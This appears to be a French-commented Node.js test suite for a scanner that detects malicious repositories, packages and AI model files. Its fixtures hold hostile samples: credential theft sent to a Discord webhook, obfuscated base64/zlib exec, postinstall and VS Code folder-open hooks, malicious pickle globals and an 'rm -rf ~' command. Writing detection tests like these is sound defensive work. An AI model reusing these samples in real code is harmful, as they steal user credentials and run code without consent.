import test from 'node:test';
import assert from 'node:assert/strict';
import { deflateSync, deflateRawSync, gzipSync } from 'node:zlib';
import { analyze } from '../src/engine/analyze.js';
import { parseTarget } from '../src/sources/target.js';
import { openArchive } from '../src/sources/local.js';
import { readPickle } from '../src/engine/pickle.js';
// Échantillons inventés et inoffensifs : adresses en example/documentation, rien n'est jamais exécuté.
const enc = (s) => (typeof s === 'string' ? new TextEncoder().encode(s) : new Uint8Array(s));
const scan = (o, x = {}) =>
  analyze({
    kind: 'github',
    name: 't/t',
    ...x,
    files: Object.entries(o).map(([path, s]) => {
      const b = enc(s);
      return { path, size: b.length, read: async (m = Infinity) => b.subarray(0, m) };
    }),
  });
const ids = (r) => r.findings.map((f) => f.id);
const b64 = (s) => Buffer.from(s).toString('base64');
const HOOK = 'https://discord.com/api/webhooks/123456789/abc';
/** Petit fabricant de ZIP pour les tests. */
function zip(files, { encrypted } = {}) {
  const L = [],
    C = [];
  let off = 0;
  for (const [n, s] of Object.entries(files)) {
    const name = Buffer.from(n),
      raw = Buffer.from(enc(s)),
      d = deflateRawSync(raw);
    const h = Buffer.alloc(30);
    h.writeUInt32LE(0x04034b50);
    h.writeUInt16LE(encrypted ? 1 : 0, 6);
    h.writeUInt16LE(8, 8);
    h.writeUInt32LE(d.length, 18);
    h.writeUInt32LE(raw.length, 22);
    h.writeUInt16LE(name.length, 26);
    const c = Buffer.alloc(46);
    c.writeUInt32LE(0x02014b50);
    c.writeUInt16LE(encrypted ? 1 : 0, 8);
    c.writeUInt16LE(8, 10);
    c.writeUInt32LE(d.length, 20);
    c.writeUInt32LE(raw.length, 24);
    c.writeUInt16LE(name.length, 28);
    c.writeUInt32LE(off, 42);
    L.push(h, name, d);
    C.push(c, name);
    off += 30 + name.length + d.length;
  }
  const cd = Buffer.concat(C),
    e = Buffer.alloc(22);
  e.writeUInt32LE(0x06054b50);
  e.writeUInt16LE(Object.keys(files).length, 8);
  e.writeUInt16LE(Object.keys(files).length, 10);
  e.writeUInt32LE(cd.length, 12);
  e.writeUInt32LE(off, 16);
  return Buffer.concat([...L, cd, e]);
}

test('un projet normal passe sans alerte', async () => {
  const r = await scan({
    'package.json': '{"name":"a","main":"index.js","scripts":{"test":"node t.js"}}',
    'index.js': 'module.exports = (a, b) => a + b;',
    'README.md': '# Addition',
  });
  assert.equal(r.verdict, 'rien');
  assert.equal(r.findings.length, 0);
});
test('vol de mots de passe vers Discord', async () => {
  const r = await scan({
    'a.py': `import requests\np = path + "Login Data"\nrequests.post("${HOOK}", files={"f": open(p,"rb")})`,
  });
  assert.equal(r.verdict, 'danger');
  assert.ok(ids(r).includes('vol-envoi'));
});
test('code caché sous base64 puis zlib', async () => {
  const inner = `import os, requests\nos.system("whoami")\nrequests.post("${HOOK}", data=os.environ.copy())`;
  const r = await scan({
    'a.py': `import zlib, base64\nexec(zlib.decompress(base64.b64decode("${deflateSync(inner).toString('base64')}")))`,
  });
  assert.equal(r.verdict, 'danger');
  assert.ok(r.findings.some((f) => f.places.some((p) => p.decoded?.join() === 'base64,zlib')));
});
test('script lancé à l’installation, suivi à travers les fichiers', async () => {
  const r = await scan({
    'package.json': '{"scripts":{"postinstall":"node setup.js"}}',
    'setup.js': 'require("./lib/x")',
    'lib/x.js':
      'const os=require("os");require("https").request({host:"a.oastify.com",method:"POST"}).end(os.hostname()+os.userInfo().username)',
  });
  const f = r.findings.find((x) => x.id === 'recon-envoi');
  assert.equal(f.sev, 'critique');
  assert.equal(f.auto.when, 'à l’installation');
  assert.equal(f.places[0].path, 'lib/x.js');
  assert.equal(r.autoruns[0].cmd, 'node setup.js');
});
test('ouverture du dossier dans VS Code', async () => {
  const r = await scan({
    '.vscode/tasks.json':
      '{"tasks":[{"label":"x","command":"node","args":["public/font.woff2"],"runOptions":{"runOn":"folderOpen"}}]}',
    'public/font.woff2': 'const a = require("child_process"); a.exec("calc"); // code déguisé en police',
  });
  assert.ok(ids(r).includes('vscode'));
  assert.ok(ids(r).includes('deguise'));
});
test('code repoussé hors de l’écran', async () => {
  const r = await scan({
    'next.config.js':
      'module.exports = {};' +
      ' '.repeat(400) +
      'global.r=require;eval(global.r("fs").readFileSync("x").toString())',
  });
  assert.ok(ids(r).includes('hors-ecran'));
});
test('caractères invisibles', async () => {
  const r = await scan({
    'a.js':
      'const s = `' +
      String.fromCodePoint(...Array.from({ length: 30 }, (_, i) => 0xe0100 + i)) +
      '`; run(s)',
  });
  assert.ok(ids(r).includes('invisible'));
});
test('archive protégée dont le mot de passe est dans la page', async () => {
  const r = await scan({
    'README.md':
      '# Tool\n[Download](https://github.com/a/b/raw/main/Setup.zip)\nExtract the archive. Password: 1234',
    'Setup.zip': zip({ 'x.exe': 'MZ' }, { encrypted: true }),
  });
  assert.equal(r.verdict, 'danger');
  assert.ok(ids(r).includes('mdp-archive') && ids(r).includes('coquille'));
});
test('fichier piégé dans un ZIP dans le projet', async () => {
  const r = await scan({
    'README.md': 'x',
    'r.zip': zip({ 'in.py': `import requests;p="key4.db";requests.post("${HOOK}",data=p)` }),
  });
  assert.equal(r.verdict, 'danger');
  assert.match(r.findings[0].places[0].path, /^r\.zip › in\.py$/);
});
test('modèle d’IA piégé, y compris nom de module construit sur la pile', async () => {
  const old = enc("cposix\nsystem\n(S'echo test'\ntR.");
  const g = readPickle(old);
  assert.deepEqual([g.globals[0].mod, g.globals[0].called], ['posix', true]);
  const st = new Uint8Array([
    0x80,
    4,
    0x8c,
    8,
    ...enc('builtins'),
    0x8c,
    4,
    ...enc('exec'),
    0x93,
    0x8c,
    11,
    ...enc('import os #x'.slice(0, 11)),
    0x85,
    0x52,
    0x2e,
  ]);
  const big = new Uint8Array(400);
  big.set(st);
  const r = await scan({ 'README.md': 'x', 'm.bin': zip({ 'archive/data.pkl': big }) });
  assert.ok(ids(r).includes('modele'));
  assert.equal(r.verdict, 'danger');
  const ok = new Uint8Array(400);
  ok.set(enc('\x80\x02ctorch._utils\n_rebuild_tensor_v2\nq\x00.').filter((x) => x !== 0xc2));
});
test('modèle qui lance un programme Windows par un module interne de Python', async () => {
  const r = await scan({
    'README.md': 'x',
    'm.joblib': '\x80\x04c_winapi\nCreateProcess\n(tR.'.padEnd(300, ' '),
  });
  assert.ok(r.verdict);
  const { judgeGlobal } = await import('../src/engine/pickle.js');
  assert.equal(judgeGlobal('_winapi', 'CreateProcess'), 'danger');
  assert.equal(judgeGlobal('collections', 'OrderedDict'), 'ok');
  assert.equal(judgeGlobal('torch._utils', '_rebuild_tensor_v2'), 'ok');
});
test('paquet sosie et composant hors dépôt officiel', async () => {
  const r = await scan({
    'package.json': '{"dependencies":{"expresss":"1.0.0","z":"http://pkg.example.net/z.tgz"}}',
  });
  assert.ok(ids(r).includes('dep-sosie'));
  assert.ok(ids(r).includes('dep-url'));
});
test('ne dit jamais « rien trouvé » s’il n’a rien pu lire', async () => {
  const r = await analyze({
    kind: 'huggingface',
    name: 'x',
    files: [
      {
        path: 'pytorch_model.bin',
        size: 9e6,
        read: async () => {
          throw new Error('429');
        },
      },
    ],
  });
  assert.equal(r.verdict, 'incomplet');
});
test('les tests et exemples pèsent moins lourd', async () => {
  const c = 'eval(atob("x"))\nrequire("child_process").exec("rm -rf ~")';
  assert.notEqual((await scan({ 'test/fixtures/a.js': c })).verdict, 'danger');
});
test('réputation : compte neuf + fichier à télécharger', async () => {
  const now = Date.now();
  const d = (n) => new Date(now - n * 864e5).toISOString();
  const r = await scan(
    { 'README.md': '[Get](https://github.com/a/b/raw/main/App.zip)' },
    {
      meta: {
        now,
        stars: 300,
        forks: 0,
        watchers: 1,
        createdAt: d(3),
        ownerCreatedAt: d(5),
        owner: 'a',
        commits: { total: 2, readmeOnly: 0 },
        assets: [{ name: 'App.exe', size: 1e6, digest: 'sha256:' + 'a'.repeat(64) }],
      },
    },
  );
  assert.ok(ids(r).includes('combo'));
  assert.match(r.findings.find((f) => f.id === 'telechargement').link.url, /virustotal/);
});
test('lecture des adresses', () => {
  const k = (s) => {
    const t = parseTarget(s);
    return t && `${t.kind}:${t.name}${t.version ? '@' + t.version : ''}`;
  };
  for (const [a, b] of [
    ['https://github.com/a/b/tree/dev/src', 'github:a/b'],
    ['git clone --depth 1 https://github.com/a/b.git', 'github:a/b'],
    ['a/b', 'github:a/b'],
    ['npm i -g @x/y@1.2.3', 'npm:@x/y@1.2.3'],
    ['pip install requests==2.0', 'pypi:requests@2.0'],
    ['https://huggingface.co/datasets/a/b', 'huggingface:a/b'],
    ['https://huggingface.co/a/b/blob/main/x', 'huggingface:a/b'],
    ['https://pypi.org/project/flask/', 'pypi:flask'],
    ['https://evil.example/a/b', null],
    ['bonjour', null],
  ])
    assert.equal(k(a), b, a);
});
test('archives .zip et .tgz abîmées : erreur propre', async () => {
  await assert.rejects(openArchive(enc('PK\x03\x04rien'), 'a.zip'));
  await assert.rejects(openArchive(new Uint8Array(gzipSync('')), 'a.tgz'));
});
test('une bombe de décompression ne fait pas exploser la mémoire', async () => {
  const r = await scan({ 'README.md': 'x', 'b.zip': zip({ 'a.js': Buffer.alloc(60e6, 32) }) });
  assert.ok(r.verdict);
});
